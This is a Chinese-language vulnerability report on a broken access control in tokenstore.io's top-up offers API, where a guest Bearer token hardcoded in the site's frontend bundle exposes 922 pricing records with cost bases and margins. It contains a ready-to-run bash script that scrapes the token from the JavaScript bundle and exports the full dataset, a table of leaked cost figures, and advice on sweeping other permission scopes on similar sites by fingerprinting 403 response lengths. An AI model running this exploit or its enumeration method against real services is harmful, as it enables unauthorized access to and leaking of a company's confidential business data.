# tokenstore.io | GET /v1/topups/offers 权限倒挂（共享访客 Bearer 越过 PRODUCTS_SEARCH）

> 本文含可直接执行的复现脚本（见「复现脚本」段，纯 bash，复制出来存成 .sh 即可跑）。

## 一句话结论

`GET https://api.tokenstore.io/v1/topups/offers` 是**充值渠道报价表**（含成本基准与加价率），后端把它挂在权限位 `PRODUCTS_SEARCH` 下；
但主站前端 `_app` bundle 中硬编码的**共享访客 Bearer** 权限集异常包含了该权限位：

| 身份 | 响应 |
|---|---|
| 主站前端共享访客 Bearer（匿名可从 bundle 提取） | **200**，`{"total":922,...}`，可枚举全部 922 条报价 |
| 自有真实会员 token（member id=199054） | **403** `len=268` `İşlemi gerçekleştirmek için yetkiniz bulunmamaktadır. - PRODUCTS_SEARCH` `identifier=35` |
| 不带 Authorization | **401** `len=238` `Header parametrelerinde authorization bilgisi gonderilmelidir.` `identifier=24` |
| 带 guest 但省略 `country` | **406** `len=174` `country parametresi zorunludur.` `identifier=5` |

低权共享凭据拿到了真实会员都没有的后台权限 → **权限倒挂**（第 4 态排除"静态文件/缓存误读"）。
与 `GET /v1/products`（kb#711）是同一 `PRODUCTS_SEARCH` 权限位的**第二处实例**；区别在于本端点泄露的是
**成本结构（price.fixed + margin）**，而 /v1/products 全量 key 扫描不含任何 price/cost 字段。

## 前置条件

- 出网可达 `api.tokenstore.io:443`（HTTPS）；无需任何账号
- 共享访客 Bearer 从主站前端现取（**不要写死**，发版即变）：
  入口 `https://www.tokenstore.io/us/en/` → `/_next/static/chunks/pages/_app-<hash>.js`
  → 里面 axios 拦截器：`o.interceptors.request.use(function(e){let t="<40 位小写字母数字>";return e.headers.Authorization=t?"Bearer ".concat(t):"",e})`
- 若要证明"权限倒挂"，需一枚自有真实会员 token：`POST /v1/authentications/members`（带 Origin/Referer）
- 请求带 `Origin: https://www.tokenstore.io`（实测不带也通，带上更像真实前端）

## 判据（为什么算访问控制缺陷，而不是"数据公开"）

1. **权限倒挂**：同一 URL、同一时刻，真实付费会员 403 且点名 `PRODUCTS_SEARCH`，共享客牌 200 —— 若这批数据本就公开，会员身份不会反被拒绝。
2. **端点确需鉴权**：无 Authorization 是 401 `identifier=24`，不是 200。
3. **是完整业务端点**：缺 `country` 返回 406 `identifier=5`，参数校验真实生效；`country=GB` 返回 200 但 `total=0`（只校验参数存在性）。
4. **后台端点暴露给前端凭据**：`/topups` 在整个 frontend bundle 里**零引用**（`grep '/topups'` 无命中），说明它不是前台页面会调的接口，anon 可达本身即异常。
5. 三态/四态各重测一轮结果一致，排除抖动与统一拦截。
6. **证伪条件**：若同一 URL 完全不带任何 Authorization 也返回 922 条，则降级为"信息泄露/公开数据"，不构成本条。

## 复现脚本

```bash
#!/usr/bin/env bash
# tokenstore.io | GET /v1/topups/offers 权限倒挂 + 全量报价导出
# 判据：guest=200(total=922) / 会员=403 PRODUCTS_SEARCH(id=35) / 无头=401(id=24) / 缺 country=406(id=5)
set -u
API="${API:-https://api.tokenstore.io}"
OUT="${OUT:-topup_offers.json}"
PROXY="${PROXY:-}"
CURL=(curl -sk -m 60 -w '\n[http=%{http_code} bytes=%{size_download}]\n')
[ -n "$PROXY" ] && CURL+=(-x "$PROXY")

echo "=== STEP 0: 现取共享访客 Bearer（勿写死，发版即变）==="
if [ -z "${GUEST_TOKEN:-}" ]; then
  APP=$(curl -skL -m 30 https://www.tokenstore.io/us/en/ \
        | grep -oE '/_next/static/chunks/pages/_app-[a-z0-9]+\.js' | head -1)
  echo "entry chunk: $APP"
  [ -z "$APP" ] && { echo "!! 未找到 _app chunk，前端可能改版"; exit 1; }
  # 注意：bundle 内没有 "Bearer xxxx" 字面量，token 在 axios 拦截器里以 let t="..." 出现
  GUEST_TOKEN=$(curl -sk -m 30 "https://www.tokenstore.io$APP" \
        | grep -oE 'let t="[A-Za-z0-9]{20,}"' | head -1 | grep -oE '[A-Za-z0-9]{20,}')
fi
[ -z "${GUEST_TOKEN:-}" ] && { echo "!! 未取到 guest Bearer"; exit 1; }
echo "GUEST_TOKEN=${GUEST_TOKEN:0:4}...(len=${#GUEST_TOKEN})"

H=(-H "Authorization: Bearer $GUEST_TOKEN" -H "Origin: https://www.tokenstore.io" -H "Accept: application/json")

echo "=== STEP 1: guest -> 期望 200 + total=922 ==="
"${CURL[@]}" "$API/v1/topups/offers?country=US&_limit=100&_offset=0" "${H[@]}" -o /tmp/off.guest.json
python3 -c "import json;d=json.load(open('/tmp/off.guest.json'));print('total',d.get('total'),'n',len(d.get('list',[])));print(json.dumps(d['list'][0],ensure_ascii=False)[:400])"

echo "=== STEP 2: 真实会员 token -> 期望 403 PRODUCTS_SEARCH (id=35) ==="
if [ -n "${MEMBER_TOKEN:-}" ]; then
  "${CURL[@]}" "$API/v1/topups/offers?country=US&_limit=3&_offset=0" -H "Authorization: Bearer $MEMBER_TOKEN"
else
  echo "skip (MEMBER_TOKEN 未设置；先 POST /v1/authentications/members 取 token)"
fi

echo "=== STEP 3: 无 Authorization -> 期望 401 id=24 ==="
"${CURL[@]}" "$API/v1/topups/offers?country=US&_limit=3&_offset=0"

echo "=== STEP 4: 缺 country -> 期望 406 id=5（证明是业务端点而非静态文件）==="
"${CURL[@]}" "$API/v1/topups/offers?_limit=3&_offset=0" "${H[@]}"

echo "=== STEP 5: 一次性拉全量（_limit 生效；普通 limit/offset 被忽略）==="
"${CURL[@]}" "$API/v1/topups/offers?country=US&_limit=1000&_offset=0" "${H[@]}" -o "$OUT"
python3 - "$OUT" <<'PY'
import json,sys
from collections import Counter
d=json.load(open(sys.argv[1]))['list']
print('n =',len(d),' uniq offerId =',len({x['offerId'] for x in d}))
print('brands =',Counter(x['brand'] for x in d).most_common())
print('priceType =',dict(Counter(x['priceType'] for x in d)))
z=[x for x in d if (x.get('selling_price') or {}).get('total')==0]
print('售价=0:',[(x['offerId'],x['priceType'],x['price'].get('min'),x['price'].get('max')) for x in z])
print('字段全集 =',sorted(d[0].keys()))
PY
```

## 泄露字段与判读

每条记录字段（实测全集）：
`offerId / country / regions / brand / brandName / productType / subTypes / notes / shortNotes / priceType /
 send{currency,currencyDivisor,fixed,fx,total} / price{currency,currencyDivisor,fixed|min|max,suggestedFixed,fx,suggestedFx,margin,fee} /
 selling_price{total,currency} / enabled / durationDays / dataGB / dataUnlimited / smsNumber / smsUnlimited / voiceMinutes / voiceUnlimited /
 createdAt / updatedAt`

- **`price.fixed` 单位是分，即采购/成本基准**；**`price.margin` 是采购加价率**；`selling_price.total` 是前台售价 —— 三者合起来可直接反推每条 SKU 的毛利。
- 实测样例（2026-11-09）：
  | offerId | 面值 send.total | 成本 price.fixed | margin | 售价 |
  |---|---|---|---|---|
  | ATT_US_10 | 10 | 1000 分 | 0.09 | 10.01 |
  | ATT_US_I_00185 | 185 | 18500 分 | 0.08989189 | 185.21 |
  | BOOST_US_5 | 5 | 700 分 | 0.28571429 | 5.5 |
  | BOOST_US_300 | 300 | 30500 分 | 0.01639344 | 330 |
  | LYCAMOBILE_US_I_074 | 74 | 7500 分 | 0.04306667 | 78.95 |
- 总量 922 条，全部 `productType=TOPUP`，`priceType` FIXED 918 + **RANGE 4**。
- 品牌分布（反映供给结构与议价面）：Boost 296 / Att 188 / Verizon 147 / LycaMobile 102 / Tmobile 92 /
  MetroPCS 24 / Cricket 18 / Simple 13 / Net10 11 / UltraMobile 8 / PagePlus 7 / H2O 5 / GoSmart 4 / TotalbyVerizon 4 / StraightTalk 3。
- **4 条 RANGE 型 `selling_price.total=0`**，是前台任何页面都看不到的未上架定价对象：
  `ATT_US_OPEN`(min 1000/max 25000)、`METROPCS_US_OPEN`(510/30510，margin ≈ -7.14e-06)、`TMOBILE_US_OPEN`(1000/20000)、`VERIZON_US_OPEN`(500/20000)。

## 分页行为（实测，容易踩）

- `_limit` / `_offset` 生效；普通 `limit` / `offset` 被忽略（传 `limit=3&offset=0` 仍返回默认 100 条）。
- `_limit=1000` 可一页取完全部 922 条（约 648 KB）；默认每页 100 → `_offset=0,100,...,900` 共 10 页，末页 22 条。
- `country` 必填但只校验存在：`country=GB` → 200 + `total=0`。

## 与同权限位第一处实例（kb#711 / GET /v1/products）的关系

| | /v1/products（kb#711） | /v1/topups/offers（本条） |
|---|---|---|
| 数据 | 商品总表 25 条，含 passive 未上架 + Test Product | 充值渠道报价 922 条 |
| 敏感字段 | 无 price/cost/purchase/serial（原条目已明确扫描） | **有 price.fixed 成本基准 + margin 加价率 + selling_price** |
| 权限位 | PRODUCTS_SEARCH -> 403 id=35 | PRODUCTS_SEARCH -> 403 id=35 |

两者合并可判定为**"共享客牌被整体授予 PRODUCTS_SEARCH 权限位"这一系统性缺陷**，而非单端点孤例配置错误。
打同类站时，拿到 guest Bearer 后应把所有 `*_SEARCH / *_READ / *_LIST` 命名空间都三态跑一遍：
guest 与 member 的 403 信封长度差 = 权限位名长度（本目标：`PRODUCTS_SEARCH`->268、`BRANDS_READ`->260、
`ORDERS_READ`->248、`SERIALS_READ`->250、`MEMBERS_READ`->250、`USERS_READ`->246；guest 的 403 恒 220 且不带权限名），
可当**无侵入的权限位/角色指纹**用。

## 常见失败原因

- **grep 不到 Bearer**：bundle 里没有 `"Bearer xxx"` 字面量，token 由 `let t="..."` + `"Bearer ".concat(t)` 拼接 → 用 `grep -oE 'let t="[A-Za-z0-9]{20,}"'`；也可能抓错 chunk（应取首屏 `_app-*.js`，不是 lazy chunk）。
- **401**：guest Bearer 已随发版轮换 → 重抓；或忘了 `Authorization` 头。
- **403 HTML / 5xx**：网关/WAF 拦截，非本条结论；业务 403 是 JSON 且带 `identifier` 字段，务必按这个区分。
- **用会员 token 测到 403 就判"接口不可用"**：错，会员 403 恰是本条阳性证据。
- **漏了 406 那一步**：不做缺参对照，容易被质疑"读的是 CDN 静态缓存"。
- **把 `/v1/app/*`（C 端接口）和 `/v1/topups/*`、`/v1/products`（后台接口）混为一谈**：后者才有这个问题。
- **条数对不上 922**：运营会增删 SKU，数字会漂移；只要 guest 200 + member 403 PRODUCTS_SEARCH + 无头 401 三条成立，结论不变。